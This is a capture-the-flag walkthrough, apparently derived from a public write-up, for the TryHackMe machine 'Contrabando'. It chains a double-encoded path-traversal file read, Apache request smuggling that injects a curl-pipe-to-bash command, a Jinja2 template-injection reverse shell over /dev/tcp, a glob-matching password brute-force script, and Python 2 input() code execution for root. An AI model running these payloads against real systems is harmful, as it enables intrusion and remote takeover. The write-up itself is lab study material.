# Contrabando

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B4634219B199D4B9`
> Repository: Elyasuuuuu/write-up
> Original path: TryHackMe/Contrabando.md
> Source: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/Contrabando.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** TryHackMe
**Difficulty:** 

## Description

"Never tell me the odds."* A hard-rated machine chaining vulnerabilities across a reverse proxy, a Docker backend, an internal Flask service, and two creative privilege escalation paths. Expect LFI, CVE-2023-25690 HTTP request smuggling, Jinja2 SSTI, bash glob matching, and Python 2 input() code execution. Objectives: Exploit LFI to map the dual-Apache architecture Smuggle a POST request to achieve RCE in a backend container Pivot to an internal Flask service and exploit SSTI Escalate from hansolo to root via vault and app.py

## Concept

"Never tell me the odds."* A hard-rated machine chaining vulnerabilities across a reverse proxy, a Docker backend, an internal Flask service, and two creative privilege escalation paths. Expect LFI, CVE-2023-25690 HTTP request smuggling, Jinja2 SSTI, bash glob matching, and Python 2 input() code execution. Objectives: Exploit LFI to map the dual-Apache architecture Smuggle a POST request to achieve RCE in a backend container Pivot to an internal Flask service and exploit SSTI Escalate from hansolo to root via vault and app.py

## Objective

Reproduce the documented solution for Contrabando and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Reconnaissance (command 2)
- Local File Inclusion
- Verify CRLF injection

## Tools

nmap, burpsuite, curl, python, file, docker

## Phases

### recon: Reconnaissance

Add to /etc/hosts: The main site links to /page/home.html. Directory fuzzing on /page/ with extensions reveals index.php and gen.php.

```bash
nmap -sS -p- --min-rate 5000 
nmap -sV -sC -p 22,80
```

**Expected:** reveals index.

### recon: Reconnaissance (command 2)

Add to /etc/hosts: The main site links to /page/home.html. Directory fuzzing on /page/ with extensions reveals index.php and gen.php.

Documented artifact:
  contrabando.thm

**Expected:** reveals index.

### analysis: Local File Inclusion

The /page/ endpoint passes user input to readfile(). Standard traversal is blocked by the proxy, but double URL encoding bypasses the filter: Read /etc/apache2/sites-available/000-default.conf to confirm a backend on port 8080.

```bash
/page/%2e%2e%252f%2e%2e%252f%2e%2e%252f%2e%2e%252f%2e%2e%252f%2e%2e%252f%2e%2e/etc/passwd
```

### exploitation: Verify CRLF injection

A 200 OK response suggests the backend processed the smuggled prefix.

**Expected:** GET /page/index.php%20HTTP/1.1%0d%0aFoo:%20baarr HTTP/1.1
Host: contrabando.thm

### analysis: Smuggle a POST to gen.php

Craft a smuggled POST with a reverse shell payload in the length parameter: URL-encode the entire payload and send via Burp or curl --path-as-is. Catch the shell as www-data inside the Docker container.

Documented artifact:
GET /page/gen.php HTTP/1.1
Host: backend-server:8080

POST /gen.php HTTP/1.1
Host: backend-server:8080
Content-Type: application/x-www-form-urlencoded
Content-Length: 

length=1;$(curl -s /shell.sh|bash) HTTP/1.1
Host: contrabando.thm

### lateral_movement: Stage 3 — Internal Network Pivot

From the container, scan the Docker network: Port 5000 on {target_ip} runs a Werkzeug/Flask application. Use Ligolo-ng, chisel, or SSH tunneling to reach it from your attack box.

```bash
./nmap -min-rate 5000 {target_ip}/24
```

### analysis: Confirm SSTI

Host a file containing {{7*7}} and submit its URL via POST: If the response contains 49, SSTI is confirmed.

```bash
curl -s -X POST "http://:5000/" \
  -d "website_url=http:///test.html"
```

### analysis: File read via file://

Read /proc/self/environ and /proc/self/cmdline to map the application path and user.

Documented artifact:
website_url=file:///home/hansolo/app/app.py

### exploitation: Reverse shell

Host a Jinja2 RCE payload: Catch the shell as hansolo and grab the user flag.

**Expected:** {{request.application.__globals__.__builtins__.__import__('os').popen('bash -c "bash -i >& /dev/tcp//4444 0>&1"').read()}}

### exploitation: vault — Glob pattern bypass

/usr/bin/vault compares user input to /root/password with unquoted variables: In bash, [[ == ]] without quotes performs glob matching. Input * matches any non-empty string and prints /root/secrets.

```bash
if [[ $content == $user_input ]]; then
```

### exploitation: Brute-force the password

Brute one character at a time by appending *: This recovers the password for sudo python2 /opt/generator/app.py.

```python
import subprocess, string

CMD = ["sudo", "/usr/bin/bash", "/usr/bin/vault"]
CHARS = string.ascii_letters + string.digits + string.punctuation
CHARS = CHARS.replace("*", "").replace("?", "").replace("[", "").replace("]", "")

password = ""
while True:
    found = False
    for c in CHARS:
        proc = subprocess.run(CMD, input=f"{password}{c}*\n",
                              text=True, capture_output=True)
        if "Password matched!" in proc.stdout:
            password += c
            found = True
            break
    if not found:
        break
print(f"Password: <REDACTED_SECRET>")
```

### exploitation: app.py — Python 2 input() RCE

In Python 2, input() evaluates input as code (equivalent to eval(raw_input())): Root shell obtained. Read the root flag.

```bash
sudo python2 /opt/generator/app.py
# enter recovered password when prompted
# at the "add words" prompt:
__import__("os").system("/bin/bash")
```

## Source

- Repository: `Elyasuuuuu/write-up`
- Path: `TryHackMe/Contrabando.md`
- Commit: `601933df3314a85d7fd873102befe0d8d300a458`
- URL: https://github.com/Elyasuuuuu/write-up/blob/601933df3314a85d7fd873102befe0d8d300a458/TryHackMe/Contrabando.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
